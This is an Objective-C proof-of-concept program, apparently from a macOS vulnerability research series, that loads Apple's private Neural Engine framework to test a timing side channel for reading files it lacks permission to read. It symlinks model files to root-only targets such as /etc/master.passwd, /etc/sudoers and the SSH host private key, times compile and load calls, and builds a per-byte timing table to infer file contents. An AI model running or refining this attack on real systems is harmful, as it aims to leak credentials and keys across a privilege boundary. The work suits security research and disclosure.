// ane_content_extract.m — Test Espresso JSON parser error differentiation for content extraction
// The Espresso parser reads file content as JSON. Different content may produce
// different response times or error behaviors, even though error codes are redacted.
// Phase 14.3

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>
#include <dlfcn.h>
#include <stdio.h>
#include <sys/time.h>
#include <sys/stat.h>

static double now_us(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return tv.tv_sec * 1000000.0 + tv.tv_usec;
}

static id g_modelClass = nil;
static id g_client = nil;

static BOOL init_ane(void) {
    void *fw = dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_LAZY);
    if (!fw) { printf("[!] Cannot load AppleNeuralEngine\n"); return NO; }

    g_modelClass = NSClassFromString(@"_ANEModel");
    if (!g_modelClass) { printf("[!] _ANEModel not found\n"); return NO; }

    Class clientClass = NSClassFromString(@"_ANEClient");
    if (!clientClass) { printf("[!] _ANEClient not found\n"); return NO; }

    SEL connSel = NSSelectorFromString(@"sharedConnection");
    if (![clientClass respondsToSelector:connSel]) { printf("[!] No sharedConnection\n"); return NO; }

    NSMethodSignature *sig = [clientClass methodSignatureForSelector:connSel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:clientClass];
    [inv setSelector:connSel];
    [inv invoke];
    id __unsafe_unretained result = nil;
    [inv getReturnValue:&result];
    g_client = result;

    if (!g_client) { printf("[!] sharedConnection returned nil\n"); return NO; }
    printf("[+] ANE client initialized\n");
    return YES;
}

typedef struct {
    BOOL success;
    double time_us;
} CompileResult;

static CompileResult compile_path(NSString *path) {
    CompileResult r = {NO, 0};

    NSURL *url = [NSURL fileURLWithPath:path];
    NSString *key = @"test";
    SEL modelSel = NSSelectorFromString(@"modelAtURL:key:");
    NSMethodSignature *sig = [g_modelClass methodSignatureForSelector:modelSel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:g_modelClass];
    [inv setSelector:modelSel];
    [inv setArgument:&url atIndex:2];
    [inv setArgument:&key atIndex:3];
    [inv invoke];
    id __unsafe_unretained model = nil;
    [inv getReturnValue:&model];

    if (!model) return r;

    SEL compileSel = NSSelectorFromString(@"compileModel:options:qos:error:");
    sig = [g_client methodSignatureForSelector:compileSel];
    inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:g_client];
    [inv setSelector:compileSel];
    [inv setArgument:&model atIndex:2];
    NSDictionary *opts = @{};
    [inv setArgument:&opts atIndex:3];
    unsigned int qos = 0;
    [inv setArgument:&qos atIndex:4];
    NSError *err = nil;
    [inv setArgument:&err atIndex:5];

    double t0 = now_us();
    [inv invoke];
    double t1 = now_us();

    BOOL success = NO;
    [inv getReturnValue:&success];
    r.success = success;
    r.time_us = t1 - t0;

    return r;
}

static CompileResult load_path(NSString *path) {
    CompileResult r = {NO, 0};

    NSURL *url = [NSURL fileURLWithPath:path];
    NSString *key = @"test";
    SEL modelSel = NSSelectorFromString(@"modelAtURL:key:");
    NSMethodSignature *sig = [g_modelClass methodSignatureForSelector:modelSel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:g_modelClass];
    [inv setSelector:modelSel];
    [inv setArgument:&url atIndex:2];
    [inv setArgument:&key atIndex:3];
    [inv invoke];
    id __unsafe_unretained model = nil;
    [inv getReturnValue:&model];

    if (!model) return r;

    // Try loadModel instead of compileModel
    SEL loadSel = NSSelectorFromString(@"loadModel:options:qos:error:");
    if (![g_client respondsToSelector:loadSel]) {
        // Try alternative
        loadSel = NSSelectorFromString(@"loadModel:error:");
        if (![g_client respondsToSelector:loadSel]) return r;

        sig = [g_client methodSignatureForSelector:loadSel];
        inv = [NSInvocation invocationWithMethodSignature:sig];
        [inv setTarget:g_client];
        [inv setSelector:loadSel];
        [inv setArgument:&model atIndex:2];
        NSError *err = nil;
        [inv setArgument:&err atIndex:3];

        double t0 = now_us();
        [inv invoke];
        double t1 = now_us();
        r.time_us = t1 - t0;
        return r;
    }

    sig = [g_client methodSignatureForSelector:loadSel];
    inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:g_client];
    [inv setSelector:loadSel];
    [inv setArgument:&model atIndex:2];
    NSDictionary *opts = @{};
    [inv setArgument:&opts atIndex:3];
    unsigned int qos = 0;
    [inv setArgument:&qos atIndex:4];
    NSError *err = nil;
    [inv setArgument:&err atIndex:5];

    double t0 = now_us();
    [inv invoke];
    double t1 = now_us();
    r.time_us = t1 - t0;

    return r;
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("=== ANE Content Extraction via Parser Error Differentiation ===\n");
        printf("UID: %d, PID: %d\n\n", getuid(), getpid());

        if (!init_ane()) return 1;

        NSString *tmpDir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"ane_extract"];
        [[NSFileManager defaultManager] createDirectoryAtPath:tmpDir
                                  withIntermediateDirectories:YES attributes:nil error:nil];

        // === Test 1: Does content affect timing? ===
        // Create model directories with different file contents
        printf("=== Test 1: Content-Dependent Timing ===\n");

        struct {
            const char *label;
            const char *content;
            size_t len;
        } content_tests[] = {
            {"empty", "", 0},
            {"single_brace", "{", 1},
            {"valid_json_empty", "{}", 2},
            {"valid_json_obj", "{\"a\":1}", 7},
            {"invalid_json", "not json", 8},
            {"binary", "\x00\x01\x02\x03", 4},
            {"xml_tag", "<?xml", 5},
            {"plist_header", "bplist00", 8},
            {"long_json", "{\"aaaa\":\"bbbb\",\"cccc\":\"dddd\",\"eeee\":\"ffff\"}", 44},
            {"espresso_key", "{\"espresso\":{\"net\":{}}}", 22},
            {"espresso_valid", "{\"layers\":[],\"storage\":{}}", 25},
            {NULL, NULL, 0}
        };

        for (int i = 0; content_tests[i].label; i++) {
            // Create model directory with symlink
            NSString *modelDir = [tmpDir stringByAppendingFormat:@"/content_test_%d", i];
            [[NSFileManager defaultManager] createDirectoryAtPath:modelDir
                                      withIntermediateDirectories:YES attributes:nil error:nil];

            // Write content as model.espresso.net
            NSString *netFile = [modelDir stringByAppendingPathComponent:@"model.espresso.net"];
            NSData *data = [NSData dataWithBytes:content_tests[i].content length:content_tests[i].len];
            [data writeToFile:netFile atomically:YES];

            // Run compile 3 times
            double times[3];
            for (int j = 0; j < 3; j++) {
                CompileResult r = compile_path(modelDir);
                times[j] = r.time_us;
                usleep(50000);
            }

            printf("  %20s (%3zu B): %8.0f %8.0f %8.0f us\n",
                   content_tests[i].label, content_tests[i].len,
                   times[0], times[1], times[2]);
        }

        // === Test 2: Symlink to root-only files — timing comparison ===
        printf("\n=== Test 2: Symlink Target Timing Comparison ===\n");

        struct {
            const char *label;
            const char *target;
        } symlink_tests[] = {
            {"passwd", "/etc/passwd"},
            {"master.passwd", "/etc/master.passwd"},
            {"sudoers", "/etc/sudoers"},
            {"hosts", "/etc/hosts"},
            {"resolv.conf", "/etc/resolv.conf"},
            {"ssh_host_rsa_key", "/etc/ssh/ssh_host_rsa_key"},
            {"shadow (if exists)", "/etc/shadow"},
            {"krb5.conf", "/etc/krb5.conf"},
            {"pam.d_login", "/etc/pam.d/login"},
            {"nonexistent", "/etc/this_does_not_exist_xyz"},
            {NULL, NULL}
        };

        for (int i = 0; symlink_tests[i].label; i++) {
            NSString *modelDir = [tmpDir stringByAppendingFormat:@"/symlink_test_%d", i];
            [[NSFileManager defaultManager] createDirectoryAtPath:modelDir
                                      withIntermediateDirectories:YES attributes:nil error:nil];

            // Create symlink model.espresso.net → target
            NSString *netFile = [modelDir stringByAppendingPathComponent:@"model.espresso.net"];
            [[NSFileManager defaultManager] removeItemAtPath:netFile error:nil];
            symlink(symlink_tests[i].target, [netFile fileSystemRepresentation]);

            double times[5];
            for (int j = 0; j < 5; j++) {
                CompileResult r = compile_path(modelDir);
                times[j] = r.time_us;
                usleep(30000);
            }

            printf("  %20s: %8.0f %8.0f %8.0f %8.0f %8.0f us\n",
                   symlink_tests[i].label,
                   times[0], times[1], times[2], times[3], times[4]);
        }

        // === Test 3: loadModel timing comparison ===
        printf("\n=== Test 3: loadModel Path Timing ===\n");
        for (int i = 0; symlink_tests[i].label && i < 5; i++) {
            NSString *modelDir = [tmpDir stringByAppendingFormat:@"/symlink_test_%d", i];
            double times[3];
            for (int j = 0; j < 3; j++) {
                CompileResult r = load_path(modelDir);
                times[j] = r.time_us;
                usleep(30000);
            }
            printf("  %20s: %8.0f %8.0f %8.0f us (loadModel)\n",
                   symlink_tests[i].label, times[0], times[1], times[2]);
        }

        // === Test 4: Can we distinguish JSON "{" from non-JSON via timing? ===
        printf("\n=== Test 4: JSON vs Non-JSON Content Discrimination ===\n");
        printf("Testing if Espresso parser takes different time for valid JSON start vs binary\n");

        // Create 256 model dirs, each with a single byte as content
        double byte_times[256];
        for (int b = 0; b < 256; b++) {
            NSString *modelDir = [tmpDir stringByAppendingFormat:@"/byte_%d", b];
            [[NSFileManager defaultManager] createDirectoryAtPath:modelDir
                                      withIntermediateDirectories:YES attributes:nil error:nil];
            uint8_t byte = (uint8_t)b;
            NSString *netFile = [modelDir stringByAppendingPathComponent:@"model.espresso.net"];
            [[NSData dataWithBytes:&byte length:1] writeToFile:netFile atomically:YES];

            CompileResult r = compile_path(modelDir);
            byte_times[b] = r.time_us;

            if (b % 32 == 0) { printf("."); fflush(stdout); }
        }
        printf("\n");

        // Find outliers
        double sum = 0, min_t = 1e9, max_t = 0;
        int min_b = 0, max_b = 0;
        for (int b = 0; b < 256; b++) {
            sum += byte_times[b];
            if (byte_times[b] < min_t) { min_t = byte_times[b]; min_b = b; }
            if (byte_times[b] > max_t) { max_t = byte_times[b]; max_b = b; }
        }
        double avg = sum / 256.0;

        printf("  Average: %.0f us\n", avg);
        printf("  Min: byte 0x%02x = %.0f us\n", min_b, min_t);
        printf("  Max: byte 0x%02x = %.0f us\n", max_b, max_t);
        printf("  Range: %.0f us (%.1f%%)\n", max_t - min_t, (max_t - min_t) / avg * 100);

        // Show timing for interesting bytes
        printf("\n  Key bytes:\n");
        int interesting[] = {0x00, 0x0A, 0x20, 0x22, 0x27, 0x30, 0x41, 0x5B, 0x5D,
                             0x7B, 0x7D, 0xFF, '{', '}', '[', ']', '"', ':'};
        for (int i = 0; i < sizeof(interesting)/sizeof(int); i++) {
            int b = interesting[i];
            char c = (b >= 32 && b < 127) ? (char)b : '.';
            printf("    0x%02x '%c': %.0f us (%.1f%% of avg)\n",
                   b, c, byte_times[b], byte_times[b] / avg * 100);
        }

        // Clean up
        [[NSFileManager defaultManager] removeItemAtPath:tmpDir error:nil];

        printf("\n=== Content extraction tests complete ===\n");
    }
    return 0;
}
